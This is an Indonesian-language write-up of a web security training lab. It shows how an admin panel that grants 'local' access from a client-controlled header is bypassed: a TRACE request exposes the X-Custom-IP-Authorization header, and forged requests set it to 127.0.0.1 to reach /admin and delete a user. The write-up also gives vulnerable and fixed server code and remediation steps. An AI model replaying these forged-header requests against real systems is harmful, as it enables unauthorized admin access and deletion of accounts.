1. Ringkasan kerentanan
Panel admin aplikasi hanya diizinkan untuk "pengguna lokal". Keputusan ini dibuat berdasarkan header X-Custom-IP-Authorization yang ditambahkan front-end — sebuah nilai yang bisa dipalsukan oleh client. Dengan memalsukan header agar seolah-olah request berasal dari 127.0.0.1 (localhost), kontrol akses dapat dilewati sepenuhnya untuk memperoleh hak admin.

Celah ini juga melibatkan information disclosure: metode HTTP TRACE membocorkan header internal yang seharusnya tidak terlihat oleh pengguna.

2. Langkah eksploitasi
Tahap 1 — Recon: temukan header tersembunyi dengan TRACE

Akses /admin ditolak dengan pesan "Admin interface only available to local users". Untuk melihat apa yang sebenarnya diterima server, saya kirim ulang request dengan metode TRACE (yang membuat server meng-echo request yang diterima):

TRACE /admin HTTP/2
Host: <lab-id>.web-security-academy.net
Response memantulkan request lengkap, dan terlihat front-end otomatis menambahkan:

X-Custom-IP-Authorization: <IP-asli-saya>
Ini mengungkap bahwa akses lokal ditentukan oleh header tersebut.

Tahap 2 — Eksploitasi: palsukan header menjadi localhost

Saya gunakan Burp → Proxy → Match and Replace untuk menyisipkan header ke setiap request:

Type: Request header
Match: (kosong)
Replace: X-Custom-IP-Authorization: 127.0.0.1
(Alternatif: menambahkan header manual di Burp Repeater.)

GET /admin HTTP/2
Host: <lab-id>.web-security-academy.net
X-Custom-IP-Authorization: 127.0.0.1
Panel admin kini terbuka. Saya hapus user carlos:

GET /admin/delete?username=carlos HTTP/2
Host: <lab-id>.web-security-academy.net
X-Custom-IP-Authorization: 127.0.0.1
Lab berubah menjadi Solved.

3. Akar masalah
Server menentukan "apakah request berasal dari localhost" dengan membaca nilai sebuah header HTTP. Header adalah data yang dikendalikan client dan bisa ditimpa. Server mempercayai label ini tanpa memverifikasi sumber koneksi yang sebenarnya — sehingga identitas "lokal" dapat dipalsukan.

4. Perbaikan (Remediation)
Tentukan asal request dari sumber tepercaya di level server/jaringan, bukan dari header yang bisa diubah client:

// RENTAN: percaya header dari client
if (req.headers['x-custom-ip-authorization'] === '127.0.0.1') {
  // beri akses admin
}

// AMAN: gunakan IP koneksi sebenarnya, dan jangan samakan "lokal" dengan "admin"
const clientIp = req.socket.remoteAddress;           // sumber yang tak bisa dipalsukan client
const isLocal = clientIp === '127.0.0.1' || clientIp === '::1';
if (!isLocal || !req.user || req.user.role !== 'admin') {
  return res.status(403).end();                       // deny by default
}
Kontrol tambahan:

Nonaktifkan metode TRACE di web server/proxy (hardening standar) agar header internal tidak bocor.
Jangan jadikan "berasal dari localhost" sebagai satu-satunya syarat akses admin — tetap wajibkan autentikasi + otorisasi peran.
Jika front-end menambahkan header kepercayaan, back-end harus memastikan header serupa dari client dibuang/ditimpa, bukan diteruskan apa adanya.
5. Pelajaran
Jangan pernah percaya data dari client untuk otorisasi — header, cookie, maupun parameter semuanya bisa dipalsukan.
Information disclosure (di sini via TRACE) sering menjadi batu loncatan menuju kerentanan yang lebih serius.
Keamanan harus berdasarkan sumber yang tak bisa dimanipulasi client, bukan label yang dikirim client.
